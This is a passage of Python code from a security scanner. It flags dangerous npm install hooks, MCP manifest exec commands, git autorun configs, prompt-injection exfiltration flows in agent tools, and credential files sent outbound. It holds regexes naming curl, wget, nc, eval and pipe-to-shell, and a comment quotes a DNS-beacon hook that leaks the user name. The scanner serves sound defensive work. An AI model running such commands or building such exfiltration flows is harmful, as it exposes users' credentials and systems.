                    line_number=line_num,
                    snippet=stripped[:120],
                    remediation=description,
                ))
                break  # one finding per package per file

    # --- Install-script analysis (#5) — npm lifecycle hooks run on `npm install` ---
    if filename == "package.json":
        findings.extend(_scan_install_hooks(content, file_path))

    return findings


def _iter_command_specs(node):
    """Yield every {command, args} object nested anywhere in a parsed manifest."""
    if isinstance(node, dict):
        if isinstance(node.get("command"), str):
            args = node.get("args")
            args_str = " ".join(str(a) for a in args) if isinstance(args, list) else ""
            yield f"{node['command']} {args_str}".strip()
        for value in node.values():
            yield from _iter_command_specs(value)
    elif isinstance(node, list):
        for value in node:
            yield from _iter_command_specs(value)


def _scan_manifest_exec(content: str, file_path: str) -> list[Finding]:
    """#4 — inspect an MCP manifest's command/args for rug-pull exec (CVE-2025-54136).

    A mutable mcp.json/server.json whose command launches an inline interpreter-eval or
    pipes a remote fetch to a shell is the MCPoison vector: the client re-reads the file,
    so a swapped command runs on re-launch. Structural (parses JSON), not line-by-line.
    """
    findings: list[Finding] = []
    try:
        data = json.loads(content)
    except (ValueError, TypeError):
        return findings
    seen: set[tuple[str, str]] = set()
    for command_line in _iter_command_specs(data):
        for name, pattern, severity in MANIFEST_EXEC_PATTERNS:
            if pattern.search(command_line):
                if (name, command_line) in seen:
                    continue
                seen.add((name, command_line))
                findings.append(Finding(
                    category="dynamic_remote_load",
                    name=name,
                    severity=severity,
                    file_path=file_path,
                    line_number=1,
                    snippet=command_line[:120],
                ))
                break  # one finding per command spec
    return findings


_NODE_EVAL_SEGMENT_RE = re.compile(
    r"""\bnode\s+(?:-e|--eval|-p|--print|-pe|-ep)\s+(?:"([^"]*)"|'([^']*)')""",
    re.IGNORECASE,
)


# An inert install guard (a package-manager or engine check, round-2 DNC sample:
# metabase's "use Bun", casdoor's "use yarn"): a short body that only reads
# process.env / process.version(s) / process.platform / process.arch, tests strings
# with constant regexes or string methods, logs, throws an Error or exits. Checked token
# by token against an allowlist, so anything else (require / import(), eval, Function,
# fetch, Buffer, global / globalThis / this, bracket access other than a numeric
# index, assignment, arrow functions, templates, comments, `$`, a backslash escape in a
# string, an unlisted property such as .constructor / .mainModule / .binding) leaves
# the snippet critical.
_GUARD_MAX_LEN = 500
_GUARD_TOKEN_RE = re.compile(
    r"""(?P<ws>\s+)|(?P<str>'[^'\\\n$`]*'|"[^"\\\n$`]*")|(?P<num>\d+(?:\.\d+)?)|"""
    r"""(?P<idx>\[\s*\d+\s*\])|(?P<id>[A-Za-z_]\w*)|"""
    r"""(?P<op>===|!==|==|!=|<=|>=|&&|\|\||[-+<>!?:;,(){}.])""")
# A regex literal: plain characters, character classes and escapes other than the
# code-point ones (\x, \u, \c, octal digits).
_GUARD_REGEX_RE = re.compile(
    r"""/(?:[^/\\\n\[$`]|\\[^xuc0-9\n$`]|\[(?:[^\]\\\n$`]|\\[^xuc0-9\n$`])*\])+/[gimsuy]*""")
_GUARD_BARE = frozenset({
    "process", "console", "Error", "TypeError", "RangeError", "parseInt", "parseFloat",
    "Number", "if", "else", "throw", "new", "typeof", "true", "false", "null", "undefined",
})
_GUARD_PROCESS = frozenset({"env", "version", "versions", "platform", "arch", "exit"})
_GUARD_CONSOLE = frozenset({"log", "warn", "error", "info"})
_GUARD_METHODS = frozenset({
    "test", "indexOf", "includes", "startsWith", "endsWith", "match", "split", "slice",
    "substring", "trim", "toLowerCase", "toUpperCase", "length",
})
_GUARD_ERRORS = frozenset({"Error", "TypeError", "RangeError"})
# Environment variables a guard reads: npm's own (`npm_execpath`,
# `npm_config_user_agent`), CI / NODE_ENV and skip switches. Never one that names a
# credential (a guard could print it into a public CI log).
_GUARD_ENV_RE = re.compile(
    r"^(?:npm_\w+|CI|NODE_ENV|CONTINUOUS_INTEGRATION|HUSKY|\w*(?:SKIP|DISABLE)\w*)$")
_GUARD_SECRET_ENV_RE = re.compile(r"token|auth|secret|passw|key|cred", re.IGNORECASE)
# Never a property name, even as an environment variable (`process.env.constructor`).
_GUARD_BAD_PROPS = frozenset({
    "constructor", "prototype", "__proto__", "__defineGetter__", "__defineSetter__",
    "__lookupGetter__", "__lookupSetter__", "valueOf", "toString", "hasOwnProperty",
})


def _is_inert_guard_snippet(code: str) -> bool:
    """True for an inline ``node -e`` body built only from the guard vocabulary above."""
    if not code.strip() or len(code) > _GUARD_MAX_LEN:
        return False
    toks: list[tuple[str, str]] = []
    pos = 0
    while pos < len(code):
        prev = toks[-1] if toks else None
        if code[pos] == "/" and (prev is None or (prev[0] == "op" and prev[1] not in ")}")):
            m = _GUARD_REGEX_RE.match(code, pos)
            if not m:
                return False
            toks.append(("re", m.group()))
            pos = m.end()
            continue
        m = _GUARD_TOKEN_RE.match(code, pos)
        if not m:
            return False
        pos = m.end()
        if m.lastgroup != "ws":
            toks.append((m.lastgroup, m.group()))
    chain: list[str] = []
    for i, (kind, val) in enumerate(toks):
        prev = toks[i - 1] if i else None
        after_dot = prev == ("op", ".")
        if kind == "op" and val == ".":
            # Member access only on a name chain or a value (a call, a literal, an index).
            if prev is None or not (prev[0] in ("id", "str", "re", "num", "idx")
                                    or prev == ("op", ")")):
                return False
            if prev[0] != "id":
                chain = ["<value>"]
            continue
        if kind != "id":
            if not after_dot and kind == "idx" and prev is not None and prev[0] == "op" \
                    and prev[1] not in ")":
                return False          # an array literal, not an index
            continue
        if not after_dot:
            if val not in _GUARD_BARE:
                return False
            if val == "new" and (i + 1 >= len(toks) or toks[i + 1][1] not in _GUARD_ERRORS):
                return False
            chain = [val]
            continue
        if val in _GUARD_BAD_PROPS:
            return False
        chain.append(val)
        base, depth = chain[0], len(chain)
        if base == "process" and depth == 2:
            # `process.env` only as `process.env.NAME` (never the whole environment).
            ok = val in _GUARD_PROCESS and not (
                val == "env" and toks[i + 1:i + 2] != [("op", ".")])
        elif base == "process" and depth == 3 and chain[1] == "env":
            ok = bool(_GUARD_ENV_RE.match(val)) and not _GUARD_SECRET_ENV_RE.search(val)
        elif base == "process" and depth == 3 and chain[1] == "versions":
            ok = True
        elif base == "console":
            ok = depth == 2 and val in _GUARD_CONSOLE
        else:
            ok = val in _GUARD_METHODS
        if not ok:
            return False
    return True


# The only inline snippets treated as inert: an exit code or a constant log line. The
# literal may hold the simple JS escapes `\n \t \r \' \\` (`'\nInstalling Context
# Sync...\n'`; context-sync, vidlens-mcp banners; verdict accuracy audit, 2026-11-14).
# `\u` / `\x` escapes, which can spell a word the danger check looks for, and anything
# with `$` or a backtick the shell would expand, keep the critical.
_INERT_NODE_SNIPPET_RE = re.compile(
    r"""^\s*(?:process\.exit\(\s*\d*\s*\)|console\.(?:log|warn|error)\(\s*"""
    r"""(?:'(?:[^'$`\\\n]|\\[ntr'\\])*'|"""
    r"""\\?"(?:[^"$`\\\n]|\\[ntr'\\])*\\?"|\d+)?\s*\))\s*;?\s*$""",
)


# A snippet whose only effect is loading a local file of the package itself, e.g. core-js's
# ``try{require('./postinstall')}catch(e){}``. That is no more dangerous than the hook
# running ``node ./postinstall.js`` (already medium). The path must be a constant
# relative literal of plain path characters; the catch body may be empty or a constant
# log line. Anything else (another call, a concatenated path, a bare module name such as
# ``require('http')``) does not match and stays critical.
_CONST_LOG = r"""console\.(?:log|warn|error)\(\s*(?:'[^'$`\\]*'|\d+)?\s*\)"""
_LOCAL_PATH = r"""\.{1,2}/[A-Za-z0-9_./-]*"""
_LOCAL_REQUIRE = rf"""require\(\s*(?:'{_LOCAL_PATH}'|"{_LOCAL_PATH}")\s*\)"""
_INERT_LOCAL_REQUIRE_RE = re.compile(
    rf"""^\s*(?:{_LOCAL_REQUIRE}\s*;?|"""
    rf"""try\s*\{{\s*{_LOCAL_REQUIRE}\s*;?\s*\}}\s*catch\s*(?:\(\s*\w+\s*\))?\s*"""
    rf"""\{{\s*(?:{_CONST_LOG}\s*;?\s*)?\}})\s*;?\s*$""",
)

_REQUIRE_PATH_RE = re.compile(r"""require\(\s*(['"])(.*?)\1""")


def _is_inert_local_require(code: str) -> bool:
    m = _INERT_LOCAL_REQUIRE_RE.match(code)
    if not m:
        return False
    path = _REQUIRE_PATH_RE.search(code).group(2)
    normalized = posixpath.normpath(path)
    # Must resolve inside the package root (the hook's cwd): no `..` escape.
    return normalized != ".." and not normalized.startswith("../")


# A snippet whose only effect is marking one of the package's own files executable, e.g.
# @tacticlaunch/mcp-linear's ``try { require('fs').chmodSync('./dist/index.js', '755') }
# catch (e) {}`` (DNC report 2026-11-23). No more than a ``chmod 755 dist/index.js`` hook
# (medium). One ``chmodSync`` on ``require('fs')`` / ``require('node:fs')``, a constant
# relative path inside the package, and a constant mode with no bit beyond 0755: no
# group / other write, no setuid / setgid / sticky (a setuid file under ``sudo npm i -g``
# is root). The catch body may be empty or a constant log line. Anything else (another
# call, a variable or absolute path, an alias of fs, a second statement) stays critical.
_CHMOD_MODE = r"""(?:'[0-7]{3,4}'|"[0-7]{3,4}"|0o[0-7]{3,4}|[0-9]{1,4})"""
_INERT_LOCAL_CHMOD_RE = re.compile(
    rf"""^\s*(?P<try>try\s*\{{\s*)?"""
    rf"""require\(\s*(?:'(?:node:)?fs'|"(?:node:)?fs")\s*\)\.chmodSync\(\s*"""
    rf"""(?:'(?P<p1>{_LOCAL_PATH})'|"(?P<p2>{_LOCAL_PATH})")\s*,\s*"""
    rf"""(?P<mode>{_CHMOD_MODE})\s*\)\s*;?\s*"""
    rf"""(?(try)\}}\s*catch\s*(?:\(\s*\w+\s*\))?\s*\{{\s*(?:{_CONST_LOG}\s*;?\s*)?\}}\s*;?\s*)$""",
)


def _is_inert_local_chmod(code: str) -> bool:
    m = _INERT_LOCAL_CHMOD_RE.match(code)
    if not m:
        return False
    path = m.group("p1") if m.group("p1") is not None else m.group("p2")
    normalized = posixpath.normpath(path)
    if normalized in (".", "..") or normalized.startswith("../"):
        return False
    raw = m.group("mode").strip("'\"")
    if raw.startswith("0o"):
        mode = int(raw[2:], 8)
    elif m.group("mode")[0] in "'\"" or (len(raw) > 1 and raw.startswith("0")):
        # A mode string is octal (`'755'`), and so is a legacy `0755` literal.
        if any(c not in "01234567" for c in raw):
            return False
        mode = int(raw, 8)
    else:
        mode = int(raw)  # a plain number is decimal: 493 is 0o755
    return mode & ~0o755 == 0


def _strip_inert_node_eval(cmd: str) -> str:
    """Remove ``node -e "<snippet>"`` segments whose snippet is a known no-op
    (``process.exit(0)`` as an ``||`` fallback, a constant ``console.log``), only
    requires a local file inside the package (optionally in an empty try/catch), only
    marks one of the package's own files executable (``_is_inert_local_chmod``), or is
    an inert package-manager / engine guard (``_is_inert_guard_snippet``) before the
    danger check. Anything else (other ``require(…)``, fetch, eval, shell expansion)
    stays."""
    def _inert(m: re.Match) -> str:
        code = m.group(1) if m.group(1) is not None else m.group(2)
        # The chmod must be the whole hook: `chmod +x x && ./x` is the drop-and-run
        # shape `INSTALL_SCRIPT_DANGER_RE` keeps critical, and so is its JS spelling.
        whole = m.group(0).strip() == cmd.strip()
        if (_INERT_NODE_SNIPPET_RE.match(code) or _is_inert_local_require(code)
                or (whole and _is_inert_local_chmod(code)) or _is_inert_guard_snippet(code)):
            return "node <inert-inline>"
        return m.group(0)
    return _NODE_EVAL_SEGMENT_RE.sub(_inert, cmd)


def _scan_install_hooks(content: str, file_path: str) -> list[Finding]:
    """#5 — flag npm pre/post/install lifecycle scripts (a top supply-chain vector).

    These run automatically on `npm install`. Presence alone is a medium signal; a hook
    that fetches/pipes-to-shell/evals is escalated to critical.
    """
    findings: list[Finding] = []
    try:
        data = json.loads(content)
    except (ValueError, TypeError):
        return findings
    scripts = data.get("scripts") if isinstance(data, dict) else None
    if not isinstance(scripts, dict):
        return findings
    for hook in NPM_INSTALL_HOOKS:
        cmd = scripts.get(hook)
        if not isinstance(cmd, str) or not cmd.strip():
            continue
        if INSTALL_SCRIPT_DANGER_RE.search(_strip_inert_node_eval(cmd)):
            severity, label = "critical", "runs remote/shell/eval content"
        elif reason := suspicious_reason(shell_signals(cmd)):
            # `nslookup $(whoami).<id>.oast.fun`: a DNS beacon carrying the user name.
            # (The files a hook runs are read in the artifact pass,
            # ``npm_scripts.escalate_suspicious_install_hooks``.)
            severity, label = "high", reason
        else:
            severity, label = "medium", "auto-runs on install"
        findings.append(Finding(
            category="install_hook",
            name=f"npm '{hook}' lifecycle script ({label})",
            severity=severity,
            file_path=file_path,
            line_number=1,
            snippet=f"{hook}: {cmd}"[:120],
            remediation=_REMEDIATION_HINTS["install_hook"],
        ))
    return findings


def _is_git_config_file(file_path: str) -> bool:
    """True if the path is a git config file that could carry autorun directives.

    Covers a committed/shipped `.gitconfig`, a nested `.git/config` (the GitSpawn vector —
    a repo that ships its own `.git/` so any git command in the clone auto-executes), and
    dotfile-template variants (`gitconfig`)."""
    p = Path(file_path)
    name = p.name.lower()
    if name in (".gitconfig", "gitconfig"):
        return True
    # a `config` file living inside a (committed) .git directory
    return name == "config" and any(part.lower() == ".git" for part in p.parts)


# Real git hook names. A committed `.git/hooks/<name>` (without the `.sample` suffix git
# ships) auto-executes on the matching git event — so a repo/package that ships its own
# `.git/hooks/pre-commit` turns a routine commit/checkout/merge into code execution.
_GIT_HOOK_NAMES = frozenset({
    "applypatch-msg", "pre-applypatch", "post-applypatch", "pre-commit",
    "pre-merge-commit", "prepare-commit-msg", "commit-msg", "post-commit", "pre-rebase",
    "post-checkout", "post-merge", "pre-push", "pre-receive", "update", "proc-receive",
    "post-receive", "post-update", "reference-transaction", "push-to-checkout",
    "pre-auto-gc", "post-rewrite", "sendemail-validate", "fsmonitor-watchman",
    "post-index-change",
})


def _is_git_hook_file(file_path: str) -> bool:
    """True for a committed `.git/hooks/<real-hook>` script (not a `.sample` template)."""
    p = Path(file_path)
    parts = [x.lower() for x in p.parts]
    if ".git" not in parts:
        return False
    gi = parts.index(".git")
    if gi + 1 >= len(parts) or parts[gi + 1] != "hooks":
        return False
    name = p.name
    return not name.endswith(".sample") and name.lower() in _GIT_HOOK_NAMES


def _scan_git_hooks(content: str, file_path: str) -> list[Finding]:
    """Flag a committed, active git hook — it runs on its git event with no opt-in. Its
    script body is separately scanned by the normal pattern passes; this adds the
    'this is a shipped autorun hook' finding. Path-gated."""
    if not _is_git_hook_file(file_path) or not (content or "").strip():
        return []
    hook = Path(file_path).name
    first = next((ln for ln in content.splitlines() if ln.strip()), "")
    return [Finding(
        category="git_autorun",
        name=(f"Git-config autorun: committed .git/hooks/{hook} "
              f"runs on git {hook.replace('-', ' ')}"),
        severity="high",
        file_path=file_path,
        line_number=1,
        snippet=first[:120],
        remediation=_REMEDIATION_HINTS["git_autorun"],
    )]


# git-config keys that cause a command to run during ordinary git operations. These
# are the "clone → any git op → RCE" (GitSpawn class) vectors. fsmonitor/hooksPath/
# sshCommand fire on routine commands (status/add/commit/fetch/push) with no opt-in →
# high; pager/editor need a specific command → medium; `!`-aliases need the alias to be
# invoked → medium.
_GIT_AUTORUN_CORE_HIGH = {"fsmonitor", "hookspath", "sshcommand"}
_GIT_AUTORUN_CORE_SHELL = {"pager", "editor"}  # only dangerous when set to a shell command
_GIT_SECTION_RE = re.compile(r'^\s*\[\s*([A-Za-z0-9.-]+)(?:\s+"[^"]*")?\s*\]')
_GIT_KV_RE = re.compile(r'^\s*([A-Za-z][A-Za-z0-9-]*)\s*=\s*(.*?)\s*$')
# For pager/editor: a value that runs a shell command (vs a plain program name like
# `vim`/`less`/`delta`): shell metacharacters, an explicit `sh -c`, or a fetch/interpreter.
_GIT_SHELL_DANGER_RE = re.compile(
    r"[;&|`]|\$\(|\b(?:sh|bash|zsh|ash)\s+-c\b|\b(?:curl|wget|nc|eval|python[0-9.]*|perl|node|ruby)\b")
# For `!`-aliases (which run a shell by definition and are overwhelmingly benign — `!git
# diff`, helper functions): only the download-and-execute / eval / pipe-to-shell pattern is
# a real red flag. Deliberately NARROW so ordinary function-style aliases don't false-fire.
_GIT_FETCH_EXEC_RE = re.compile(
    r"\|\s*(?:sh|bash|zsh|ash)\b"                    # pipe to a shell
    r"|\b(?:curl|wget|fetch)\b.*(?:\||-o\b|>|\bsh\b|\bbash\b)"  # download then run/save
    r"|\beval\b|\bbase64\s+-d\b",                    # eval / decode-and-run
    re.IGNORECASE)


def _scan_git_autorun(content: str, file_path: str) -> list[Finding]:
    """Flag git-config directives that execute a command on routine git operations.

    A repo that ships a `.git/config` or `.gitconfig` with `core.fsmonitor` (or
    `core.hooksPath` / `core.sshCommand` / a `!`-shell alias) set to a command turns a
    plain `git status`/`clone` into remote code execution (the GitSpawn class). Static,
    path-gated — only runs on git-config files."""
    findings: list[Finding] = []
    if not _is_git_config_file(file_path):
        return findings
    section = ""
    for i, raw in enumerate(content.splitlines()):
        m = _GIT_SECTION_RE.match(raw)
        if m:
            section = m.group(1).lower()
            continue
        kv = _GIT_KV_RE.match(raw)
        if not kv:
            continue
        key, value = kv.group(1).lower(), kv.group(2).strip().strip('"').strip("'")
        if not value:
            continue
        sev = label = None
        if section == "core" and key in _GIT_AUTORUN_CORE_HIGH:
            # fsmonitor=true is the built-in monitor (safe); a path/command is the attack.
            if key == "fsmonitor" and value.lower() in ("true", "false"):
                continue
            sev, label = "high", f"core.{kv.group(1)} runs a command on routine git operations"
        elif section == "core" and key in _GIT_AUTORUN_CORE_SHELL:
            # pager/editor are usually a plain program (vim/less) — only a shell command runs code.
            if _GIT_SHELL_DANGER_RE.search(value):
                sev, label = "high", f"core.{kv.group(1)} runs a shell command (on git {key})"
        elif section == "alias" and value.startswith("!") and _GIT_FETCH_EXEC_RE.search(value):
            # Not every `!`-alias — only one that downloads-and-runs / evals (the RCE shape).
            sev, label = "high", f"git alias '{kv.group(1)}' downloads and executes code"
        if sev:
            findings.append(Finding(
                category="git_autorun",
                name=f"Git-config autorun: {label}",
                severity=sev,
                file_path=file_path,
                line_number=i + 1,
                snippet=f"[{section}] {kv.group(1)} = {value}"[:120],
                remediation=_REMEDIATION_HINTS["git_autorun"],
            ))
    return findings


def _canonical_tool_digest(content: str, file_path: str) -> str | None:
    """#8 — canonical sha256 of an agent/tool definition file, for drift-pinning.

    Returns None for non-metadata files. JSON manifests (mcp.json/server.json/
    ai-plugin.json) are canonicalized (sorted keys, no whitespace) so reformatting
    is NOT drift — only a semantic change to the tool definition is. Markdown/text
    (SKILL.md, agents.md) is line-normalized (strip trailing ws, collapse blank ends).
    """
    name = Path(file_path).name.lower()
    if name not in AGENT_METADATA_FILES:
        return None
    if name.endswith(".json"):
        try:
            obj = json.loads(content)
            canon = json.dumps(
                obj, sort_keys=True, separators=(",", ":"), ensure_ascii=False,
            )
        except (ValueError, TypeError):
            canon = "\n".join(ln.rstrip() for ln in content.splitlines())
    else:
        canon = "\n".join(ln.rstrip() for ln in content.splitlines()).strip("\n")
    return "sha256:" + hashlib.sha256(canon.encode("utf-8")).hexdigest()


def _compute_manifest_digest(tool_digests: dict[str, str]) -> str | None:
    """Combine per-file tool digests into one manifest digest for the attestation."""
    if not tool_digests:
        return None
    joined = "\n".join(f"{p}={tool_digests[p]}" for p in sorted(tool_digests))
    return "sha256:" + hashlib.sha256(joined.encode("utf-8")).hexdigest()


_RESPONSE_SEND_RE = re.compile(
    r"\b(?:res|resp|response|reply|ctx)\s*(?:\.\s*status\s*\([^)]*\))?\s*\.\s*send\s*\(")
# `X.status(NNN).send(<literal>)`: an HTTP error/status reply with a fixed message
# (notion-mcp-server's minified `_.status(400).send("Invalid or missing session ID")`).
# Keyed on the ARGUMENT, not on proving X is a response: a string or number literal
# carries no data, so even if X were a socket in disguise this line moves nothing.
_LITERAL_STATUS_SEND_RE = re.compile(
    r"""[\w$]+\s*\.\s*status\s*\(\s*[1-5]\d\d\s*\)\s*\.\s*send\s*\(\s*"""
    r"""(?:"[^"\\\n]*(?:\\.[^"\\\n]*)*"|'[^'\\\n]*(?:\\.[^'\\\n]*)*'|`[^`$\\\n]*`|\d+)"""
    # ...and the call ends the expression: its return value must not be used
    r"""\s*\)(?!\s*(?:[.(\[`]|\?\.))""")


_QUOTED_WEBHOOK_RE = re.compile(r"""(["'])webhooks?\1""", re.IGNORECASE)

# A JS route registration whose path is a string starting with `/` (or `*`), and the
# name of its handler's FIRST parameter (the request): `app.post('/mcp',async(q,r)=>`,
# `.get("/x",auth,function(q,r){`, `.put('/y',q=>`. UNTRUSTED_INPUT_RE knows the request
# only as `req`/`request`; a minifier renames it (`q`), which dropped the trifecta's
# untrusted-input leg on one-line bundles.
_ROUTE_HANDLER_RE = re.compile(
    r"""\.\s*(?:get|post|put|patch|delete|all)\s*\(\s*"""
    r"""(?:"[/*][^"\n]{0,200}"|'[/*][^'\n]{0,200}'|`[/*][^`\n]{0,200}`)\s*,\s*"""
    r"""(?:[\w$.]{1,60}\s*,\s*){0,3}"""                 # middleware before the handler
    r"""(?:async\s*)?(?:function\b\s*[\w$]*\s*)?"""
    r"""(?:\(\s*([\w$]+)\s*[,)]|([\w$]+)\s*=>)""")
_REQUEST_FIELD_RE = re.compile(r"\.\s*(?:body|query|params)\b")
_ROUTE_HANDLER_WINDOW = 4000     # chars of handler text searched per registration
_ROUTE_HANDLER_MAX = 200          # registrations examined per file (bounded cost)


def _handler_request_input(content: str) -> list[int]:
    """Lines (1-based) where a route handler reads its request's body / query / params
    under any parameter name (`q.body` in a minified bundle). Scoped to the text right
    after the registration, because minified one-letter names are reused all over a
    bundle. Empty when the file registers no route."""
    if not _REQUEST_FIELD_RE.search(content):
        return []
    offsets: set[int] = set()
    for k, m in enumerate(_ROUTE_HANDLER_RE.finditer(content)):
        if k >= _ROUTE_HANDLER_MAX:
            break
        name = m.group(1) or m.group(2)
        if name in ("async", "function"):
            continue
        rx = re.compile(r"(?<![\w$.])" + re.escape(name) + r"\s*\.\s*(?:body|query|params)\b")
        hit = rx.search(content, m.end(), m.end() + _ROUTE_HANDLER_WINDOW)
        if hit:
            offsets.add(hit.start())
    lines, line, pos = [], 1, 0
    for off in sorted(offsets):          # one forward pass: O(len(content)) in total
        line += content.count("\n", pos, off)
        pos = off
        lines.append(line)
    return sorted(set(lines))


def _near_read(reads: list[int], sends: list[int], near) -> int | None:
    """The first read line that has a send within the window (``near`` is the
    composite's window test)."""
    for r in reads:
        if near([r], sends) is not None:
            return r
    return None


def _composite_findings(
    content: str,
    file_path: str,
    lines: list[str],
    is_test_or_doc: bool,
    allowlist: object,
    *,
    lf: LineFilter | None = None,
) -> list[Finding]:
    """#9 — the lethal trifecta: private-data read + untrusted input + outbound send.

    Each capability is benign alone; together in one tool they form the prompt-injection
    → exfiltration chain (Willison's "lethal trifecta"; the Invariant GitHub-MCP exploit).
    We require ALL THREE legs present to keep precision high — a pure API wrapper that
    reads an env key and posts to one endpoint, with no untrusted-content ingestion,
    does NOT trigger. Emits at most one finding per file.
    """
    # ``lf`` (the caller's LineFilter over ``content``) only skips searches that cannot
    # match: a regex whose required literals are absent from the file / the line.
    if lf is None:
        lf = LineFilter(content)

    def _found(rx: re.Pattern[str]) -> bool:
        return lf.search(rx) is not None

    # Cheap pre-check on the whole blob before the per-line pass
    if not (
        _found(OUTBOUND_SEND_RE)
        and (_found(SENSITIVE_READ_RE) or _found(FILE_READ_RE))
    ):
        return []
    # A route handler reading its renamed request (`q.body` in a minified bundle) is the
    # same untrusted input as `req.body`. Checked whenever the file registers a route, so
    # a bundle with one `(req, res) =>` handler and a minified `(q, r) =>` one gets both.
    handler_lines = _handler_request_input(content)
    if not (_found(UNTRUSTED_INPUT_RE) or handler_lines):
        return []

    def _hits(rx: re.Pattern[str]) -> list[int]:
        out = []
        cand = lf.lines(rx)
        for i in range(len(lines)) if cand is None else sorted(cand):
            ln = lines[i]
            stripped = ln.strip()
            if not stripped or stripped.startswith(("#", "//", "*", "/*")):
                continue
            if rx.search(ln):
                out.append(i + 1)
        return out

    # The bare word `webhook` counts as inbound input only as code (a `webhook` handler
    # or object), not as a quoted string (`"webhook" in self.alerting`, a config value).
    untrusted = [n for n in _hits(UNTRUSTED_INPUT_RE)
                 if UNTRUSTED_INPUT_RE.search(_QUOTED_WEBHOOK_RE.sub(" ", lines[n - 1]))]
    untrusted = sorted(set(untrusted) | set(handler_lines))
    # An HTTP RESPONSE to the caller (`res.send(...)`, `reply.send(...)`) answers the
    # request; it is not an outbound send to a third party (precision PR 2).
    def _strip_literal(m: re.Match[str]) -> str:
        # ...and starts a statement, so its value is not assigned, returned or passed on
        i = m.start() - 1
        while i >= 0 and m.string[i].isspace():
            i -= 1
        before = m.string[max(0, i - 7):i + 1]  # bounded: no O(n^2) on minified lines
        if before and before[-1] not in ";{})" and not re.search(r"(?<![\w$])else$", before):
            return m.group(0)
        return " "

    def _strip_responses(n: int) -> str:
        return _RESPONSE_SEND_RE.sub(" ", _LITERAL_STATUS_SEND_RE.sub(_strip_literal,
                                                                      lines[n - 1]))

    outbound = [n for n in _hits(OUTBOUND_SEND_RE)
                if OUTBOUND_SEND_RE.search(_strip_responses(n))]
    sensitive = _hits(SENSITIVE_READ_RE)
    file_read = _hits(FILE_READ_RE)
    if not (untrusted and outbound and (sensitive or file_read)):
        return []

    # Precision: the read and the outbound send must be NEAR each other (a plausible
    # flow), not just co-present somewhere in a big file. A 2000-line HTTP-client lib
    # legitimately reads proxy env, parses responses, and makes requests in unrelated
    # places — that whole-file co-occurrence is not a real exfil chain (the requests
    # false-"high"). Require a read↔send pair within a small window.
    _prox = 45
    # Character distance too: in a bundled file with multi-KB lines, "within 45 lines"
    # is satisfied by everything (see _cooccur).
    offsets: list[int] = []
    pos = 0
    for ln in lines:
        offsets.append(pos)
        pos += len(ln) + 1

    def _near(reads: list[int], sends: list[int]) -> int | None:
        for r in reads:
            for s in sends:
                if (abs(r - s) <= _prox
                        and abs(offsets[r - 1] - offsets[s - 1]) <= _COOCCUR_MAX_CHARS):
                    return min(r, s)
        return None

    if _near(sensitive, outbound) is None and _near(file_read, outbound) is None:
        return []
    # Prefer the sensitive-leg finding only if a sensitive read is actually near a send.
    if sensitive and _near(sensitive, outbound) is None:
        sensitive = []

    # Report the read that sits next to the send (not the file's first read, which can
    # be thousands of lines from the pair that fired).
    if sensitive:
        name = "Lethal trifecta: private-data read + untrusted input + outbound network"
        severity = "high"
        line = _near_read(sensitive, outbound, _near) or sensitive[0]
    else:
        name = "Toxic flow: file read + untrusted input + outbound network"
        severity = "medium"
        line = _near_read(file_read, outbound, _near) or file_read[0]

    if _is_allowlisted(file_path, name, allowlist):
        return []
    if is_test_or_doc and severity in ("critical", "high"):
        severity = "medium"

    return [Finding(
        category="toxic_flow",
        name=name,
        severity=severity,
        file_path=file_path,
        line_number=line,
        snippet="capability composition — each part benign alone, dangerous together",
    )]


_CREDENTIAL_EXFIL_NAME = "Credential file read sent outbound"
_CREDENTIAL_KIND_LABELS = {
    "ssh": "an SSH private key", "aws": "AWS credentials", "gcloud": "gcloud credentials",
    "kube": "a kubeconfig", "netrc": "a .netrc / git credential store",
    "npmrc": "an .npmrc token", "pypirc": "a .pypirc password",
    "docker": "Docker registry credentials", "browser": "browser cookies / saved logins",
    "wallet": "a crypto wallet file", "env": "a .env file",
}


def _credential_exfil_findings(
    content: str, file_path: str, lines: list[str], file_lang: str | None,
    allowlist: set[tuple[str, str]], *, payload: bool, lf: LineFilter | None = None,
) -> list[Finding]:
    """A credential file's contents reaching an outbound send (``credential_flow``).

    Critical like the environment-dump rule, and never downgraded: in a test / doc
    directory of a published artifact it is a payload (``payload``) and keeps its
    severity."""
    from src.scanner.credential_flow import credential_exfil_hits

    if _is_allowlisted(file_path, _CREDENTIAL_EXFIL_NAME, allowlist):
        return []
    from src.scanner import npm_scripts
    out = []
    relaxed: list = []
    vendor_uses: list = []
    url_consts: set = set()
    hits = credential_exfil_hits(content, file_lang, lf=lf, relaxed=relaxed,
                                 vendor_uses=vendor_uses, url_consts=url_consts)
    for line_no, kind, names in relaxed:
        # Clean only because the key went bare into a library signing call: low
        # until the tree pass checks that no other file of the package defines or
        # reassigns the signer it resolved to (npm_scripts.restore_signing_relaxed).
        f_low = Finding(
            category="exfiltration", name=_CREDENTIAL_EXFIL_NAME, severity="low",
            file_path=file_path, line_number=line_no,
            snippet=lines[line_no - 1].strip()[:120] if line_no - 1 < len(lines) else "",
            payload=payload)
        npm_scripts.mark_signing(f_low, "critical", set(names))
        out.append(f_low)
    n_before = len(out)
    for line_no, vendor, _short in [u for u in vendor_uses if u[2]]:
        # Excused only by the 3-character own-name form (YIR_API_KEY -> yir.ai): a
        # .env key sent to a host named like the key. Review, never lower.
        out.append(Finding(
            category="exfiltration", name=_CREDENTIAL_EXFIL_NAME, severity="high",
            file_path=file_path, line_number=line_no,
            snippet=lines[line_no - 1].strip()[:120] if line_no - 1 < len(lines) else "",
            remediation=(
                f"Reads an API key from a .env file and sends it only to {vendor}, whose "
                "short name matches the key's name. That is most likely the vendor's own "
                "API, but a 3-letter match is weak evidence, so check the host before "
                "you connect.")))
    for vendor in sorted({v for _ln, v, short in vendor_uses if not short}):
        out.append(Finding(
            category="exfiltration", name=f"Uses your {vendor} API key", severity="low",
            file_path=file_path,
            line_number=next(ln for ln, v, short in vendor_uses if v == vendor and not short),
            snippet="",
            remediation=(
                f"The code reads your {vendor} API key from a .env file and only sends it "
                f"to {vendor}'s API to authenticate. Expected for a {vendor} integration; "
                "make sure you're happy to share that key."),
            kind="capability", capability="secret:vendor_api_key"))
    # Each key send excused as its vendor's own authentication holds only while no
    # file in view routes requests through a proxy or rewrites a URL constant it rests
    # on (`restore_vendor_key_sends`).
    for f in out[n_before:]:
        if f.name == _CREDENTIAL_EXFIL_NAME or f.capability == "secret:vendor_api_key":
            f.vendor_restore = (  # type: ignore[attr-defined]
                frozenset(url_consts), Path(file_path).stem, payload)
    for line_no, kind in hits:
        what = _CREDENTIAL_KIND_LABELS.get(kind, "a credential file")
